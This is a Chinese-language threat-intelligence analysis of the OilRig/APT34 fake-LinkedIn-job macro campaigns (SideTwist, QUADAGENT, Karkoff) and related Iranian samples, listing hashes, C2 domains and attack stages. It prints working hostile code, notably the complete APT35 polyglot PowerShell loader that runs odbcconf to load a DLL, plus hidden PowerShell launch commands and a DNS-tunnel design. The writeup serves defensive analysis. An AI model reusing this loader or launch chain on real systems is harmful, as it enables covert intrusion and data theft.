# [APT] OilRig（APT34）LinkedIn假招聘恶意宏文档与反沙箱DNS隧道后门

* **攻击类型**：国家级 APT 定向鱼叉投递与多通道隐蔽控守（LinkedIn 私信假招聘文档投递、失陷政府邮箱转发 PE/宏诱饵、假系统报错弹窗掩护、硬件鼠标反沙箱校验、DNS 进度信标与 HTTPS/HTTP/DNS 隧道三级回退后门）
* **活跃时间与地区**：**2016 年年中（或更早）– 2021 年 4 月**（Check Point 与 Unit 42 核心追踪行动；关联本地伊朗系实样库延伸至 **2025 年 6 月 – 2026 年 8 月**） · 重点波及**黎巴嫩**及**中东**多国政府机构、军队邮箱系统、技术服务提供商与企业（亦曾波及美国企业） · 原文披露时间线与定量指标：
  * 2018 年 1 月：使用 `ThreeDollars` 投递文档向中东某政府实体投放 `ISMAgent` 及 `QUADAGENT`（`AdobeAcrobatLicenseVerify.ps1`）。
  * **2018 年 5 月 30 日、6 月 3 日、6 月 26 日**：针对同一中东国家发起三波定向鱼叉攻击（5 月 30 日与 6 月 3 日两波瞄准一家技术服务提供商，6 月 26 日瞄准另一家政府实体），均伪装来自同国某失陷政府机构邮箱；`QUADAGENT` 系 Unit 42 记录的 OilRig 第 12 款定制工具。
  * 2018–2019 年：经 `DNSpionage`（2018）与 `HardPass`（2019）行动持续利用 LinkedIn 私信投递含宏职位文档；2019 年“Lab Dookhtegan”在 Telegram 泄露 APT34 工具源码后，该组织持续重构载荷以规避检测。
  * **2021 年 1 月 – 4 月**：自黎巴嫩提交至 VirusTotal 的 `Job-Details.doc` 揭示新后门 `SideTwist`；同期多份使用相同 `requestbin.net` 隧道的宏文档投递 `.NET` 后门 `Karkoff` 变体（内含黎巴嫩政府 Exchange 服务器 `mail.army.gov[.]lb` 凭据）。
  * 原文未披露具体受害人数或财务损失金额；本地已归档 4 份伊朗系关联实样（含 770 字节 `APT35.PS1`、1.97 MB 伪 `.docx` OLE2、901 KB 混淆 JS 及 21,076 字节 `iis.ps1`）。
* **涉事软件与样本**：
  * **威胁组织与恶意家族**：**OilRig**（又名 **APT34**、**Helix Kitten**）；核心载荷包括 **`SideTwist`**、**`QUADAGENT`**、**`Karkoff`**、**`ISMAgent`**（`ThreeDollars` 投递）及前序关联工具 `DNSpionage`、`TONEDEAF` / `TONEDEAF 2.0`（本地样品库同挂载关联伊朗系实样：`APT35-TriplePolyglot-OdbcConf`、`MuddyWater-AIGeneratedDecoy-Doc`、`MuddyWater-HeavyObf-JS`、`CharmingKitten-APT35-Tunnel`）。
  * **2021 年 `SideTwist` 招聘宏文档行动（Check Point Research）**：
    * 假招聘诱饵文档：`Job-Details.doc`（假冒美国弗吉尼亚州 IT 咨询公司 **Ntiva** 招聘文档；MD5：`6615c410b8d7411ed14946635947325e`；SHA-1：`9bba72ac66af84253b55dd7789afc90e0344bf25`；SHA-256：`13c27e5049a7fc5a36416f2c1ae49c12438d45ce50a82a96d3f792bfdacf3dcd`）
    * 二阶段后门 `SideTwist`（MD5：`94004648630739c154f78a0bae0bec0a`；SHA-1：`273488416b5d6f1297501825fa07a5a9325e9b56`；SHA-256：`47d3e6c389cfdbc9cf7eb61f3051c9f4e50e30cf2d97499144e023ae87d68d5a`）；计划任务 `SystemFailureReporter`；校验文件 `update.xml`
    * 阶段 1 DNS 信标服务：`requestbin.net`；阶段 2 C2：`sarmsoftware[.]com`（伪装成 Flickr 仿冒网页）
    * 同期 `Karkoff` 植入物：MD5 `ab25014c3d6f77ec5880c8f9728be968`（含 `mail.army.gov[.]lb` Exchange 凭据）
  * **2018 年 `QUADAGENT` 行动（Unit 42）**：
    * Bat2exe 变体（5 月 30 日、6 月 3 日波次）：`<redacted> Technical Services.exe`（SHA-256：`5f001f3387ddfc0314446d0c950da2cec4c786e2374d42beb3acce6883bb4e63`），临时释放 `%AppData%\Roaming\Out.jpg` 并重命名为 `Office365DCOMCheck.ps1` + `Office365DCOMCheck.vbs`（注册表 `HKCU\Office365DCOMCheck`）；C2：`rdppath[.]com`
    * .NET 变体（6 月 26 日波次）：`tafahom.exe` / `Sales Modification.exe`（SHA-256：`d948d5b3702e140ef5b9247d26797b6dcdfe4fdb6f367bb217bc6b5fc79df520`），释放 `%LocalAppData%\Temp\SystemDiskClean.ps1` + `SystemDiskClean.vbs`（注册表 `HKCU\SystemDiskClean`）；C2：`cpuproc[.]com`
    * 恶意宏 Word 文档变体：SHA-256 `d7130e42663e95d23c547d57e55099c239fa249ce3f6537b7f2a8033f3aa73de`（落地 `C:\programdata\Office365DCOMCheck.ps1`，C2：`rdppath[.]com`）
    * 2018 年 1 月前序 `QUADAGENT` / `ThreeDollars` 文档：SHA-256 `1f6369b42a76d02f32558912b57ede4f5ff0a90b18d3b96a4fe24120fa2c300c`（释放 `AdobeAcrobatLicenseVerify.ps1`，C2：`acrobatverify[.]com` 解析至 `185.162.235[.]121`）与 `ThreeDollars` 文档 SHA-256 `119c64a8b35bd626b3ea5f630d533b2e0e7852a4c59694125ff08f9965b5f9cc`（关联 `msoffice-cdn[.]com` -> `185.162.235[.]121`）
  * **本地归档伊朗系关联实样（4 份）**：
    * `APT35.PS1`（`APT35-TriplePolyglot-OdbcConf`，关联 `Arda.lnk`/`Arda.pdf`/`osf.zip`，滥用 `odbcconf.exe`）| SHA-256：`9acff7d8ab658232fbe8d6ca645366532489b57699fca899d7f6376bcd4a868b` | 本地路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT35-TriplePolyglot-OdbcConf_9acff7d8ab65_9acff7d8ab658232fbe8d6ca645366532489b57699fca899d7f6376bcd4a868b.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT35-TriplePolyglot-OdbcConf_9acff7d8ab658232.ps1`
    * `MuddyWater` 伪 `.docx` OLE2 复合文档（`MuddyWater-AIGeneratedDecoy-Doc`，1.97 MB，内嵌 Google C2PA 溯源图像，非 C2 证书端点 `pki[.]goog`）| SHA-256：`167d5ab70f55c100e51833fbfea44048095889c162e1330df0631423fc547409` | 本地路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MuddyWater-AIGeneratedDecoy-Doc_167d5ab70f55_167d5ab70f55c100e51833fbfea44048095889c162e1330df0631423fc547409.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MuddyWater-AIGeneratedDecoy-Doc_167d5ab70f55c100.docx`
    * `MuddyWater` 901 KB 偏移混淆 JS（`VfZUSQi6oerKau.js` / `MuddyWater-HeavyObf-JS`）| SHA-256：`c8589ca999526f247db4d3902ade8a85619f8f82338c6230d1b935f413ddcb3d` | 本地路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MuddyWater-HeavyObf-JS_c8589ca99952_c8589ca999526f247db4d3902ade8a85619f8f82338c6230d1b935f413ddcb3d.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MuddyWater-HeavyObf-JS_c8589ca999526f24.js`
    * `CharmingKitten / APT35` `iis.ps1`（伪装 `C:\ProgramData\Microsoft\Diagnostic\Java Update Services.exe`，Plink 443 反向 SSH 隧道，C2 `104[.]236[.]230[.]184`、`91[.]224[.]104[.]112`，回环 `127[.]0[.]0[.]1:49450`）| SHA-256：`2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d` | 本地路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/CharmingKitten-APT35-Tunnel_2447a57cee38_2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/CharmingKitten-APT35-Tunnel_2447a57cee38107f.ps1`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：LinkedIn 假招聘私信与失陷政府邮箱定向投递

* **行为序列与强迫交互**：
  1. **LinkedIn 招聘诱饵投递（`DNSpionage`、`HardPass` 至 `SideTwist`）**：自 2018 年 `DNSpionage` 与 2019 年 `HardPass` 行动以来，APT34 长期通过 LinkedIn 私信向选定目标投递附带恶意宏的职位机会文档。2021 年 1 月面向黎巴嫩目标的新波次延续同一诱饵风格，投递名为 `Job-Details.doc` 的恶意 Word 文档，内容冒充位于美国弗吉尼亚州的 IT 咨询公司 **Ntiva** 发布多类招聘职位。
  2. **失陷政府邮箱跳板鱼叉投递（2018 年 5–6 月 `QUADAGENT` 三波攻击）**：OilRig 事先通过凭据窃取攻陷中东某政府机构邮箱账号并以其作为真实发信跳板，先后于 **2018 年 5 月 30 日、6 月 3 日**（两次瞄准同一家未在公开搜索引擎暴露邮箱的技术服务提供商）与 **2018 年 6 月 26 日**（瞄准同国另一家政府实体）发送鱼叉钓鱼邮件，分别携带伪装 PE 附件 `<redacted> Technical Services.exe` 与 `tafahom.exe`；此外，攻击者亦沿用携带恶意宏的 Word 文档向目标投递同一 `QUADAGENT` 脚本载荷。
  3. **关联伊朗系多态与 AI 诱饵投递（本地归档实样）**：包括内嵌 Google 生成式 AI 视觉配图并伪装 `.docx` 扩展名的 1.97 MB OLE2 复合文档（`167d5ab7...`）、集快捷方式/PDF/ZIP 于一体的 `Arda.lnk` 多态文档（`9acff7d8...`），以及借失陷机构邮箱投递的 901 KB 重度混淆 JScript 加载器 `VfZUSQi6oerKau.js`（`c8589ca9...`）。
* **真实诱骗原话 / 界面文案**：

> **【诱饵文档与身份伪装标识（来自权威报告与本地实样）】**
> * `Job-Details.doc`（伪造美国弗吉尼亚州 IT 咨询公司 **Ntiva** 多个招聘岗位详情）
> * `<redacted> Technical Services.exe`、`tafahom.exe` / `Sales Modification.exe`（借同国政府机构失陷邮箱发送的伪装业务附件名）
> * `"Created by Google Generative AI"`（本地伪 `.docx` 实样内嵌图像的 C2PA 生成式 AI 诱饵标记）

#### 阶段 2：诱导“启用内容”与假系统报错弹窗掩护

* **行为序列与强迫交互**：
  1. **引导点击“启用内容”激活宏**：受害者打开 `Job-Details.doc` 或 `QUADAGENT` 宏文档（`d7130e42...`）后，文档展示招聘岗位信息或专用诱导提示图，要求用户点击 Office 安全栏的 **“启用内容（Enable Content）”** 以查看完整内容；在 `QUADAGENT` 宏文档变体中，用户启用宏后甚至不会展示任何额外正常诱饵正文，PowerShell 载荷则以 **2 号白色字体**直接隐藏在文档页眉中。
  2. **假系统报错弹窗降低警惕（`.NET` 变体 `tafahom.exe`）**：与静默运行、容易引起用户怀疑附件“无响应”的 `bat2exe` 变体不同，6 月 26 日波次投递的 `.NET` 版 `tafahom.exe` 在用户双击后主动弹出一个看似正常的严重错误对话框，提示请求处理失败并附带错误码 `2343`，同时在后台静默释放载荷。
  3. **真实文档前台掩护与隐藏窗口执行（本地实样）**：`APT35.PS1` 双击触发 `Arda.lnk` 后从文件尾部 `%PDF` 偏移切片写入 `Arda.pdf` 并在前台 `start $pd` 打开供用户浏览，随即删除 `Arda.lnk`；`CharmingKitten` `iis.ps1` 则将载荷藏于 `C:\ProgramData\Microsoft\Diagnostic\Java Update Services.exe` 并通过 `-WindowStyle Hidden` 隐藏终端窗口。
* **真实诱骗原话 / 界面文案**：

> **【Word 宏诱导提示与 `.NET` 假错误弹窗逐字原话（Unit 42）】**
> * `"Enable Content"`（“启用内容”——恶意宏文档诱饵图引导点击按钮文案）
> * `"An error occurred while processing your request. code(2343)"`（“处理您的请求时发生错误。code(2343)”——`tafahom.exe` 弹出的伪造系统错误对话框正文）

#### 阶段 3：硬件鼠标反沙箱校验、DNS 进度信标与计划任务持久化

* **行为序列与强迫交互**：
  1. **反沙箱鼠标检测与 `requestbin.net` 外传进度（`SideTwist` 阶段 1 宏）**：`Job-Details.doc` 的 `Document_Open` 与 `Document_Close` 宏激活后，先调用 `MouseAvailable` 核验当前主机是否连接实体鼠标以规避自动分析沙箱；确认处于真实终端后采集用户名与主机名（如 `John` / `John-pc`），通过外部 `DnsQuery` 函数向公开 DNS 隧道服务 `requestbin.net` 发送编码子域信标汇报宏执行进度，借第三方平台隐藏攻击者真实 C2 基础设施。
  2. **载荷落地与 5 分钟周期持久化**：
     * `SideTwist` 链：宏将内嵌可执行体先以 `.doc` 扩展名落盘再重命名为 `.exe`，同时创建标记文件 `update.xml`，并注册名为 **`SystemFailureReporter`** 的 Windows 计划任务每 **5 分钟**拉起一次后门（由于 `SideTwist` 自身无持久化且每次仅执行单条指令即退出，因此完全依赖该计划任务循环唤醒；若运行未检测到 `update.xml`，则调用 `OutputDebugString` 输出调试字符串 `"Please install visual studio 2017 and try again"` 后自行退出）。
     * `QUADAGENT` 链：`bat2exe` 变体用 RC4 解密、ZLIB 解压内嵌脚本写入 `C:\Users\<username>\AppData\Roaming\Out.jpg` 并重命名为 `Office365DCOMCheck.ps1`；.NET 变体写入 `C:\Users\<username>\AppData\Local\Temp\SystemDiskClean.ps1`；宏变体从页眉提取脚本写入 `C:\programdata\Office365DCOMCheck.ps1`。三者均释放同名 `.vbs` 辅助脚本（调用 `WScript.Shell.Run(..., 0, False)` 隐藏窗口拉起 `-ExecutionPolicy bypass -WindowStyle hidden -NoProfile` PowerShell），注册每 **5 分钟**运行一次的同名计划任务，并在 `HKCU\Office365DCOMCheck`（或 `HKCU\SystemDiskClean`）写入 `<session id>_<pre-shared key>`。
     * 本地 `APT35.PS1` 实样链：利用多态文件特性将刚刚打开的 `Arda.pdf` 直接复制为 `%LocalAppData%\PDFs\osf.zip` 并用 `Expand-Archive` 解压，随后在 `%LocalAppData%\PDFs` 下调用微软签名冷门 LOLBin **`odbcconf /a {regsvr Wow}`** 静默加载恶意 DLL。

> **【调试自检退出输出（非面向普通用户可见弹窗，Check Point Research）】**
> * `"Please install visual studio 2017 and try again"`（“请安装 Visual Studio 2017 后重试”——仅当 `update.xml` 缺失时写入 `OutputDebugString`）

#### 阶段 4：仿冒网站藏匿指令、三级协议回退隧道与持久化窃密

* **行为序列与强迫交互**：
  1. **`SideTwist` 伪装 Flickr 网页指令交互**：`SideTwist` 基于用户名、计算机名和域名计算 4 字节受害者标识，向 `sarmsoftware[.]com/search/{identifier}`（优先 HTTPS 443 端口，备选 HTTP 80）发起 GET 请求；C2 返回一个**仿冒 Flickr 外观的网页**，在 HTML 源码内嵌入 `/*Encrypted_Message_Encoded_with_Base64*/` 密文。后门解密解析出管道符分隔的 `Command Number` 与 `Command ID`（`101`/`104` 执行 Shell 命令、`102` 从服务端 `{Arg2}` 下载文件至 `{Arg1}`、`103` 上传本地 `{Arg1}` 文件），将输出加密封装为 JSON 通过 POST 发往同一 URL 后立即退出，等待 5 分钟后再次轮询。
  2. **`QUADAGENT` HTTPS → HTTP → DNS 隧道三级回退控守**：
     * 首次建连优先向 `https://www.rdppath[.]com/`（或 `cpuproc[.]com`）发起 HTTPS GET，从响应 `Set-Cookie: PHPSESSID=<session id>` 与正文获取预共享密钥；若未返回 `200 OK` 或响应无字母数字字符，代码故意执行 `1/0` 触发除零异常进入异常处理块改走明文 HTTP；若 HTTP 亦失败，则彻底回退至 **DNS 隧道**——先查询 `mail.<rand6>.<c2>` 握手，将 `<domain>\<username>:pass` 经自定义 Base64 编码后通过 `<encoded>.<rand6>.<c2>` 外传。
     * 拉取指令时携带 `Cookie: PHPSESSID=<session id>` 发起 GET；在 DNS 隧道模式下先查 `ns1.<rand6>.<c2>` 传出会话 ID，C2 以 **IPv6 地址**返回分片总数，随后依次查询 `www.<seq>.<rand6>.<c2>` 从返回的 IPv6 地址拼出消息 `hello<uuid[35]><type[1]><data>`；指令类型 `x` 使用预共享密钥做 AES 解密后直接覆写当前 `.ps1` 脚本、清除原有计划任务与 `HKCU` 注册表项、通过 `cmd /c` 拉起新脚本并回传 `bye<uuid[35]>d`（DNS 回退时按 60 字节分片查询，并以 `ns2.<rand6>.<c2>` 收尾）。
  3. **同期 `Karkoff` 与伊朗关联持久隧道**：2021 年同期宏文档投递的 `Karkoff` 后门通过互联网暴露的 Exchange 服务器（携带 `mail.army.gov[.]lb` 凭据）实现隐蔽中继；本地 `CharmingKitten` `iis.ps1` 实样则借助改名 Plink 向双容灾 C2（`104[.]236[.]230[.]184`、`91[.]224[.]104[.]112`）建立 `443` 端口反向 SSH 隧道（映射回环 `127[.]0[.]0[.]1:49450` / `9090`），利用并发 `Runspace`（`WRunner`/`PRunner`）每 60 秒轮询保活。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术（仅在 C2 HTTP 响应外层伪装 Flickr 静态网页外观）。

---

### 真实样本静态逆向与代码对抗特征

* **`SideTwist` 通信加解密（Check Point Research 逆向还原）**：
  * 载荷使用 Mersenne Twister 伪随机数生成器生成异或密钥流，每条 Base64 密文的前 4 字节大端整数即伪随机数种子：
    ```python
    def decode(msg):
        bs = base64.b64decode(msg)
        seed = int.from_bytes(bs[:4], byteorder='big')
        rng = mersenne_rng(seed)
        k = rng.get_random_number()
        key = int.to_bytes(k, length=4, byteorder='little')
        dec = "".join([chr(bs[i] ^ key[(i - 4) % 4]) for i in range(4, len(bs))])
        return dec
    ```
  * 宏代码层面延续历史 `DNSpionage` 特征，保留相同变量名 `beacher` 及 `MouseAvailable` 反沙箱检查。
* **`QUADAGENT` 隐写宏、异常跳板与 `Invoke-Obfuscation` 混淆（Unit 42 逆向还原）**：
  * **页眉白色 2 号字隐写读取（VBA）**：
    ```vbscript
    Set rng = ActiveDocument.Sections(intSection).Headers(1).Range
    ```
  * **`.NET` 假报错弹窗与隐蔽拉起指令**：
    ```csharp
    Interaction.MsgBox("An error occurred while processing your request. code(2343)", MsgBoxStyle.Critical, null);
    // 随后执行：cmd.exe /c powershell -exec bypass -file "C:\Users\Administrator\AppData\Local\Temp\SystemDiskClean.ps1"
    ```
  * **VBS 无窗口宿主与 `HKCU` 注册表持久链路**：
    ```vbscript
    CreateObject("WScript.Shell").Run "" & WScript.Arguments(0) & "", 0, False
    ```
    * 计划任务调用格式：`wscript.exe "Office365DCOMCheck.vbs" \"PowerShell.exe  -ExecutionPolicy bypass -WindowStyle hidden -NoProfile '<current PowerShell script>'  \"`
  * **PowerShell 混淆与自定义 Base64 域名安全编码**：同时叠加开源工具 `Invoke-Obfuscation` 的 **`Random Case + {} + Ticks`**（变量大小写随机化、花括号包裹与反引号 `` ` `` 插入）及 **`Reorder`**（如 `"{1}{0}" -f 'bar','foo'` 字符串格式重排）；DNS 隧道自定义 Base64 将 `=`、`/`、`+` 分别替换为 `01`、`02`、`03` 以符合域名字符集限制。
* **本地关联伊朗系实样静态提取代码与指标**：
  * **`APT35.PS1`（`9acff7d8...`，770 字节完整无外链多态加载器）**：
    ```powershell
    PowerShell  -w 1 $zf='osf.zip';$pd='Arda.pdf';$pdl='Arda.lnk';$E=$ENV:Temp;$F=$env:LocalAppData+'\PDFs';if(-not(Test-Path $pdl)){cd $E;$pdl=(dir -recurse *$pdl)[0].fullname;$pd=$E+'\'+[System.IO.Path]::GetFileNameWithoutExtension($pdl)+'.pdf'}$b=[IO.File]::ReadAllBytes($pdl);function f($ar,$su){foreach($i in 0..($ar.Length-$su.Length)){$fo=$true;foreach($j in 0..($su.Length-1)){if($ar[$i+$j] -ne $su[$j]){$fo=$false;break;}}if($fo){return $i;}}return -1;}$i=f $b ([byte[]][char[]]'%PDF');$nb=$b[$i..$b.Length];$s=[System.IO.FileStream]::new($pd,[System.IO.FileMode]::Create);$s.Write($nb,0,($nb.length));$s.close();start $pd;Remove-Item $pdl;mkdir $F -f;copy $pd $F\$zf;Expand-Archive $F\$zf $F\ -f;cd $F;Start-Sleep -Seconds 3;rm $zf;odbcconf /a `{regsvr Wow`} ;
    ```
  * **`MuddyWater` 伪 `.docx` OLE2（`167d5ab7...`）**：扩展名为 `.docx`，实测文件头魔数为传统二进制复合文档 `0xd0cf11e0a1b11ae1`（`1,977,344` 字节，可打印占比 `0.068`）；内嵌图像流保留完整 Google C2PA 证书链（`hxxp://pki[.]goog/c2pa/media-1p-ica-g3[.]crt`、`hxxp://c2pa-ocsp[.]pki[.]goog/04`、`hxxp://pki[.]goog/c2pa/core-tsa-ica-g3[.]crt`）。
  * **`MuddyWater` 901 KB JS 加载器（`c8589ca9...`）**：`901,738` 字节（UTF-8 BOM `0xefbbbf` 接 `(`），构建四重包装偏移索引函数（`v` / `z` / `f` / `B`，如 `j(L-0x3aa,X)`、`j(X-0x384,L)`）与 `while(!![])` 自校验旋转数组解码 `\x` 转义字符串池。
  * **`CharmingKitten / APT35` `iis.ps1`（`2447a57c...`）**：`21,076` 字节全明文脚本，使用 `runspacefactory` 创建并发 `Runspace`（`WRunner` / `PRunner`）配合 `while($true){ Start-Sleep 60 }` 轮询守护改名 Plink 进程。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Iran's APT34 Returns with an Updated Arsenal - Check Point Research](https://research.checkpoint.com/2021/irans-apt34-returns-with-an-updated-arsenal)
  * [OilRig Targets Technology Service Provider and Government Agency with QUADAGENT - Unit 42](https://unit42.paloaltonetworks.com/unit42-oilrig-targets-technology-service-provider-government-agency-quadagent)
* **真实下载样本**：
  * `APT35.PS1`（`APT35-TriplePolyglot-OdbcConf`）| [MalwareBazaar 9acff7d8ab658232fbe8d6ca645366532489b57699fca899d7f6376bcd4a868b](https://bazaar.abuse.ch/sample/9acff7d8ab658232fbe8d6ca645366532489b57699fca899d7f6376bcd4a868b/) | 完整 SHA-256：`9acff7d8ab658232fbe8d6ca645366532489b57699fca899d7f6376bcd4a868b` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT35-TriplePolyglot-OdbcConf_9acff7d8ab65_9acff7d8ab658232fbe8d6ca645366532489b57699fca899d7f6376bcd4a868b.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT35-TriplePolyglot-OdbcConf_9acff7d8ab658232.ps1`
  * `MuddyWater` 伪 `.docx` OLE2（`MuddyWater-AIGeneratedDecoy-Doc`）| [MalwareBazaar 167d5ab70f55c100e51833fbfea44048095889c162e1330df0631423fc547409](https://bazaar.abuse.ch/sample/167d5ab70f55c100e51833fbfea44048095889c162e1330df0631423fc547409/) | 完整 SHA-256：`167d5ab70f55c100e51833fbfea44048095889c162e1330df0631423fc547409` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MuddyWater-AIGeneratedDecoy-Doc_167d5ab70f55_167d5ab70f55c100e51833fbfea44048095889c162e1330df0631423fc547409.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MuddyWater-AIGeneratedDecoy-Doc_167d5ab70f55c100.docx`
  * `MuddyWater` 901 KB 混淆 JS（`VfZUSQi6oerKau.js` / `MuddyWater-HeavyObf-JS`）| [MalwareBazaar c8589ca999526f247db4d3902ade8a85619f8f82338c6230d1b935f413ddcb3d](https://bazaar.abuse.ch/sample/c8589ca999526f247db4d3902ade8a85619f8f82338c6230d1b935f413ddcb3d/) | 完整 SHA-256：`c8589ca999526f247db4d3902ade8a85619f8f82338c6230d1b935f413ddcb3d` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MuddyWater-HeavyObf-JS_c8589ca99952_c8589ca999526f247db4d3902ade8a85619f8f82338c6230d1b935f413ddcb3d.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MuddyWater-HeavyObf-JS_c8589ca999526f24.js`
  * `CharmingKitten / APT35` `iis.ps1`（`CharmingKitten-APT35-Tunnel`）| 来源：`live_malwarebazaar` | 完整 SHA-256：`2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/CharmingKitten-APT35-Tunnel_2447a57cee38_2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/CharmingKitten-APT35-Tunnel_2447a57cee38107f.ps1`
